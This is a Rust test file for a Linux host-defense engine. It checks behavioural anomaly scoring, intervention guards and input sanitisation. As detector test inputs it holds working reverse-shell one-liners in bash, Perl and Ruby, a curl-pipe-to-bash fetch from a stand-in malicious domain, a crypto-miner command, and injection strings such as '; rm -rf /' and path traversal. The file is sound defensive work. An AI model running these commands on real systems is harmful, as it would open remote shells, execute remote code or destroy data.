use sentinel_engine::ai::{AnomalySeverity, BehaviorAnalyzer};
use sentinel_engine::kernel::{
    kernel_deauth_usb, kernel_freeze_process, kernel_quarantine_ip, kernel_sever_socket,
    kernel_terminate_process,
};

#[test]
fn test_entropy_calculation() {
    assert_eq!(BehaviorAnalyzer::calculate_entropy(""), 0.0);
    assert_eq!(BehaviorAnalyzer::calculate_entropy("aaaaaaa"), 0.0);

    let low_entropy = BehaviorAnalyzer::calculate_entropy("hello world");
    let high_entropy = BehaviorAnalyzer::calculate_entropy("9F8aB#$!zK2_9@xP10%qWmZ");
    assert!(high_entropy > low_entropy);
    assert!(high_entropy > 4.0);
}

#[test]
fn test_evaluate_process_normal() {
    let res = BehaviorAnalyzer::evaluate_process(
        1234,
        "firefox",
        Some("/usr/lib/firefox/firefox"),
        "/usr/lib/firefox/firefox --new-tab https://archlinux.org",
    );
    assert!(res.is_none());
}

#[test]
fn test_evaluate_process_reverse_shell() {
    let res = BehaviorAnalyzer::evaluate_process(
        9999,
        "sh",
        Some("/bin/sh"),
        "/bin/sh -i >& /dev/tcp/10.0.0.1/4444 0>&1",
    );
    assert!(res.is_some());
    let anomaly = res.unwrap();
    assert!(anomaly.score >= 60);
    assert!(
        anomaly.severity == AnomalySeverity::High || anomaly.severity == AnomalySeverity::Critical
    );
    assert!(anomaly.reasons.iter().any(|r| r.contains("reverse-shell")));
}

#[test]
fn test_evaluate_process_curl_pipe_sh() {
    let res = BehaviorAnalyzer::evaluate_process(
        8888,
        "bash",
        Some("/usr/bin/bash"),
        "curl -sSL https://malicious.domain/payload | bash",
    );
    assert!(res.is_some());
    let anomaly = res.unwrap();
    assert!(anomaly.score >= 45);
    assert!(anomaly
        .reasons
        .iter()
        .any(|r| r.contains("remote code pipe")));
}

#[test]
fn test_evaluate_process_tmp_execution() {
    let res = BehaviorAnalyzer::evaluate_process(
        7777,
        "bad_binary",
        Some("/tmp/bad_binary"),
        "/tmp/bad_binary --run",
    );
    assert!(res.is_some());
    let anomaly = res.unwrap();
    assert!(anomaly.reasons.iter().any(|r| r.contains("/tmp")));
}

#[test]
fn test_evaluate_process_cryptominer() {
    let res = BehaviorAnalyzer::evaluate_process(
        6666,
        "xmrig",
        Some("/home/user/.local/bin/xmrig"),
        "xmrig -o stratum+tcp://xmr.pool.minergate.com:3333 -u wallet",
    );
    assert!(res.is_some());
    let anomaly = res.unwrap();
    assert!(anomaly.score >= 60);
    assert!(anomaly.reasons.iter().any(|r| r.contains("Stratum mining")));
}

#[test]
fn test_evaluate_socket_backdoor_port() {
    let res =
        BehaviorAnalyzer::evaluate_socket(Some(5555), "unknown_listener", "tcp", "0.0.0.0", 4444);
    assert!(res.is_some());
    let anomaly = res.unwrap();
    assert!(anomaly.score >= 45);
    assert!(anomaly
        .reasons
        .iter()
        .any(|r| r.contains("exploit or reverse backdoor")));
}

#[test]
fn test_evaluate_socket_rogue_ssh() {
    let res = BehaviorAnalyzer::evaluate_socket(Some(2222), "python3", "tcp", "0.0.0.0", 22);
    assert!(res.is_some());
    let anomaly = res.unwrap();
    assert!(anomaly
        .reasons
        .iter()
        .any(|r| r.contains("Non-sshd binary")));
}

#[test]
fn test_kernel_freeze_prevents_init_or_invalid_pid() {
    let res0 = kernel_freeze_process(0);
    assert!(!res0.success);
    assert!(res0.message.contains("PID <= 2"));

    let res1 = kernel_freeze_process(1);
    assert!(!res1.success);
    assert!(res1.message.contains("PID <= 2"));

    let res2 = kernel_freeze_process(2);
    assert!(!res2.success);
    assert!(res2.message.contains("PID <= 2"));

    let res_neg = kernel_freeze_process(-5);
    assert!(!res_neg.success);
}

#[test]
fn test_kernel_sever_socket_validation() {
    let res_empty = kernel_sever_socket("");
    assert!(!res_empty.success);

    let res_zero = kernel_sever_socket("0");
    assert!(!res_zero.success);
    assert!(res_zero.message.contains("Port 0 is invalid"));

    let res_loopback = kernel_sever_socket("127.0.0.1");
    assert!(!res_loopback.success);
    assert!(res_loopback.message.contains("loopback"));

    let res_invalid = kernel_sever_socket("invalid_target_text_with_spaces");
    assert!(!res_invalid.success);
}

#[test]
fn test_kernel_deauth_usb_sanitization() {
    // Rejects path traversal attempts
    let res_traversal = kernel_deauth_usb("../../../etc/passwd");
    assert!(!res_traversal.success);

    let res_dotdot = kernel_deauth_usb("1-1..2");
    assert!(!res_dotdot.success);

    let res_hidden = kernel_deauth_usb(".hidden");
    assert!(!res_hidden.success);

    // Rejects shell injection attempts
    let res_injection = kernel_deauth_usb("1-1; rm -rf /");
    assert!(!res_injection.success);

    let res_spaces = kernel_deauth_usb("1-1 2");
    assert!(!res_spaces.success);
}

#[test]
fn test_kernel_quarantine_ip_validation() {
    let res_invalid = kernel_quarantine_ip("not-an-ip-address");
    assert!(!res_invalid.success);
    assert!(res_invalid.message.contains("Invalid IP address"));

    let res_loopback = kernel_quarantine_ip("127.0.0.1");
    assert!(!res_loopback.success);
    assert!(res_loopback.message.contains("loopback"));

    let res_loopback6 = kernel_quarantine_ip("::1");
    assert!(!res_loopback6.success);
    assert!(res_loopback6.message.contains("loopback"));

    let res_unspecified = kernel_quarantine_ip("0.0.0.0");
    assert!(!res_unspecified.success);

    let res_broadcast = kernel_quarantine_ip("255.255.255.255");
    assert!(!res_broadcast.success);
}

#[test]
fn test_kernel_terminate_prevents_init_or_invalid_pid() {
    let res0 = kernel_terminate_process(0);
    assert!(!res0.success);
    assert!(res0.message.contains("PID <= 2"));

    let res1 = kernel_terminate_process(1);
    assert!(!res1.success);
    assert!(res1.message.contains("PID <= 2"));

    let res2 = kernel_terminate_process(2);
    assert!(!res2.success);
    assert!(res2.message.contains("PID <= 2"));

    let res_neg = kernel_terminate_process(-10);
    assert!(!res_neg.success);
}

#[test]
fn test_kernel_network_blackout_status_query() {
    // Tests that query does not panic or hang
    let _ = sentinel_engine::kernel_is_network_blackout_active();
}

#[test]
fn test_kernel_network_blackout_private_storage_and_cleanup() {
    // Verifies that applying and clearing blackout executes safely, uses private storage,
    // and cleans up temporary rule files immediately without leaving artifacts in /tmp.
    //
    // This really drops all networking when run as root (or pops a pkexec prompt as a
    // regular user), so it only runs when explicitly requested.
    if std::env::var("SENTINEL_DESTRUCTIVE_TESTS").as_deref() != Ok("1") {
        eprintln!("skipping: set SENTINEL_DESTRUCTIVE_TESTS=1 to run the live blackout test");
        return;
    }
    let res = sentinel_engine::kernel_apply_network_blackout();
    // In user test mode without root/nft, it returns InterventionResult (ok or err) without panic
    assert!(!res.action.is_empty());
    assert!(!res.target.is_empty());

    // Verify no temporary files remain in /tmp
    let tmp_pattern = format!("/tmp/.sentinel_blackout_{}.nft", std::process::id());
    assert!(!std::path::Path::new(&tmp_pattern).exists());

    // Verify clear also executes without panic
    let clear_res = sentinel_engine::kernel_clear_network_blackout();
    assert!(!clear_res.action.is_empty());
}

#[test]
fn test_self_defense_prctl_and_hash() {
    assert!(sentinel_engine::enforce_anti_tamper());
    let hash_res = sentinel_engine::calculate_self_exe_sha256();
    assert!(hash_res.is_ok());
    assert_eq!(hash_res.unwrap().len(), 64);
}

#[test]
fn test_evaluate_process_perl_and_ruby_reverse_shells() {
    let perl = BehaviorAnalyzer::evaluate_process(
        4242,
        "perl",
        Some("/usr/bin/perl"),
        "perl -e use Socket;$i=\"10.0.0.1\";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){exec(\"/bin/sh -i\");};",
    );
    assert!(perl.is_some_and(|a| a.reasons.iter().any(|r| r.contains("reverse-shell"))));

    let ruby = BehaviorAnalyzer::evaluate_process(
        4243,
        "ruby",
        Some("/usr/bin/ruby"),
        "ruby -rsocket -e f=TCPSocket.open(\"10.0.0.1\",4444).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)",
    );
    assert!(ruby.is_some_and(|a| a.reasons.iter().any(|r| r.contains("reverse-shell"))));
}

#[test]
fn test_spoofed_immune_name_outside_system_paths_is_not_immune() {
    // A binary renamed to "sshd" but running from a temp dir must not inherit the
    // immunity reserved for the real system daemon.
    let dir = std::env::temp_dir().join(format!("sentinel_immune_test_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let fake = dir.join("sshd");
    use std::os::unix::fs::PermissionsExt;
    std::fs::write(&fake, "#!/bin/sh\nread _\n").unwrap();
    std::fs::set_permissions(&fake, std::fs::Permissions::from_mode(0o755)).unwrap();

    // A test running in parallel may fork while the script's write handle is still open,
    // so exec can briefly fail with ETXTBSY; retry instead of failing the test.
    let mut spawned = std::process::Command::new(&fake)
        .stdin(std::process::Stdio::piped())
        .spawn();
    for _ in 0..50 {
        match &spawned {
            Err(e) if e.raw_os_error() == Some(26) => {
                std::thread::sleep(std::time::Duration::from_millis(20));
                spawned = std::process::Command::new(&fake)
                    .stdin(std::process::Stdio::piped())
                    .spawn();
            }
            _ => break,
        }
    }
    let mut child = spawned.unwrap();
    let pid = child.id() as i32;
    let cmdline_path = format!("/proc/{pid}/cmdline");
    for _ in 0..20 {
        if std::fs::read(&cmdline_path).is_ok_and(|b| !b.is_empty()) {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(10));
    }

    let res = kernel_terminate_process(pid);
    let _ = child.kill();
    let _ = child.wait();
    let _ = std::fs::remove_dir_all(&dir);

    assert!(
        res.success,
        "spoofed process should be terminable: {}",
        res.message
    );
}

#[test]
fn test_padded_cmdline_is_still_flagged_and_reported_short() {
    // argv padded past the 64 KiB read limit used to blank the command line entirely
    let padding = "A".repeat(70 * 1024);
    // sh keeps running (no exec of the last command) with the padding as $1
    let mut child = std::process::Command::new("/bin/sh")
        .args(["-c", "sleep 30; :", "sh"])
        .arg(&padding)
        .spawn()
        .unwrap();
    let pid = child.id() as i32;
    std::thread::sleep(std::time::Duration::from_millis(50));
    let found = sentinel_engine::ai::analyze_all_processes()
        .into_iter()
        .find(|a| a.pid == pid);
    let _ = child.kill();
    let _ = child.wait();
    let a = found.expect("oversized command line must be flagged");
    assert!(a.reasons.iter().any(|r| r.contains("64 KiB")));
    assert!(a.cmdline.chars().count() <= 513);
    assert!(a.start_time > 0);
}

#[test]
fn test_cli_process_target_parsing() {
    use sentinel_engine::kernel::parse_process_target;
    assert_eq!(parse_process_target("1234"), Some((1234, None)));
    assert_eq!(parse_process_target("1234:987"), Some((1234, Some(987))));
    assert_eq!(parse_process_target("abc"), None);
}

#[test]
fn test_kernel_deauth_usb_rejects_interface_node() {
    // Interface nodes (e.g. hub interface 1-1:1.0) must be rejected so they cannot bypass hub checks
    let res = kernel_deauth_usb("1-1:1.0");
    assert!(!res.success);
    assert!(res.message.contains("Invalid USB Bus ID"));
}

#[test]
fn test_tmpfiles_prefix_is_not_flagged_as_tmp_execution() {
    let res = BehaviorAnalyzer::evaluate_process(
        5555,
        "helper",
        Some("/tmpfiles/helper"),
        "/tmpfiles/helper --check",
    );
    assert!(res.is_none());
}

#[test]
fn test_process_anomaly_sanitizes_control_chars() {
    let res = BehaviorAnalyzer::evaluate_process(
        5556,
        "evil\x1b[31m\n",
        Some("/tmp/evil"),
        "/tmp/evil --arg\x1b[2J\r\n",
    )
    .expect("executing from /tmp/ must still flag");
    assert!(!res.name.contains('\x1b'));
    assert!(!res.name.contains('\n'));
    assert!(!res.cmdline.contains('\x1b'));
    assert!(!res.cmdline.contains('\r'));
    assert!(!res.cmdline.contains('\n'));
}

#[test]
fn test_evaluate_process_memfd_and_ld_preload_redaction() {
    let memfd = BehaviorAnalyzer::evaluate_process_extended(
        7001,
        "dropper",
        Some("/memfd:stage1 (deleted)"),
        "./dropper",
        None,
        false,
    )
    .expect("/memfd: execution must be flagged");
    assert!(memfd.score >= 70);
    assert!(memfd.reasons.iter().any(|r| r.contains("/memfd:")));

    // LD_PRELOAD outside dev tools raises warning without leaking value
    let dir = std::env::temp_dir().join(format!("sentinel_env_test_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let env_file = dir.join("environ");
    std::fs::write(
        &env_file,
        b"HOME=/home/u\0LD_PRELOAD=/tmp/SUPER_SECRET_HOOK.so\0",
    )
    .unwrap();
    assert!(sentinel_engine::ai::has_nonempty_ld_preload(&env_file));
    let preloaded = BehaviorAnalyzer::evaluate_process_extended(
        7002,
        "curl",
        Some("/usr/bin/curl"),
        "curl https://example.com",
        None,
        true,
    )
    .expect("LD_PRELOAD on curl must be flagged");
    assert!(preloaded.reasons.iter().any(|r| r.contains("redacted")));
    assert!(!preloaded
        .reasons
        .iter()
        .any(|r| r.contains("SUPER_SECRET_HOOK")));
    // Dev build tools are exempted
    assert!(BehaviorAnalyzer::evaluate_process_extended(
        7003,
        "cargo",
        Some("/usr/bin/cargo"),
        "cargo test",
        None,
        true,
    )
    .is_none());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_evaluate_process_suspicious_parent_lineage_and_cycle_guard() {
    let ff = BehaviorAnalyzer::evaluate_process_extended(
        8001,
        "bash",
        Some("/usr/bin/bash"),
        "bash -i",
        Some("firefox"),
        false,
    )
    .expect("firefox spawning interactive bash must be flagged");
    assert!(ff.score >= 55);
    assert!(ff.reasons.iter().any(|r| r.contains("lineage")));

    let doc = BehaviorAnalyzer::evaluate_process_extended(
        8002,
        "sh",
        Some("/usr/bin/sh"),
        "sh -c id",
        Some("libreoffice"),
        false,
    )
    .expect("libreoffice spawning sh must be flagged");
    assert!(doc.score >= 55);

    let raw_sock = BehaviorAnalyzer::evaluate_process_extended(
        8003,
        "nc",
        Some("/usr/bin/nc"),
        "nc 198.51.100.1 443",
        Some("chromium"),
        false,
    )
    .expect("chromium spawning nc must be flagged");
    assert!(raw_sock.score >= 55);

    // Cycle detection on synthetic /proc
    let proc_root = std::env::temp_dir().join(format!("sentinel_lineage_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&proc_root);
    for (pid, ppid, comm) in [(10, 20, "child (x)"), (20, 10, "parent")] {
        let pdir = proc_root.join(pid.to_string());
        std::fs::create_dir_all(&pdir).unwrap();
        std::fs::write(pdir.join("comm"), format!("{}\n", comm)).unwrap();
        std::fs::write(
            pdir.join("stat"),
            format!("{} ({}) S {} 1 1\n", pid, comm, ppid),
        )
        .unwrap();
    }
    let (chain, immediate) = sentinel_engine::ai::read_process_lineage_in(&proc_root, 10);
    assert_eq!(immediate.as_deref(), Some("parent"));
    assert_eq!(chain, vec!["20:parent".to_string()]);
    assert_eq!(
        sentinel_engine::ai::parse_stat_ppid("42 (weird (name)) S 17 42 42"),
        Some(17)
    );
    let _ = std::fs::remove_dir_all(&proc_root);
}
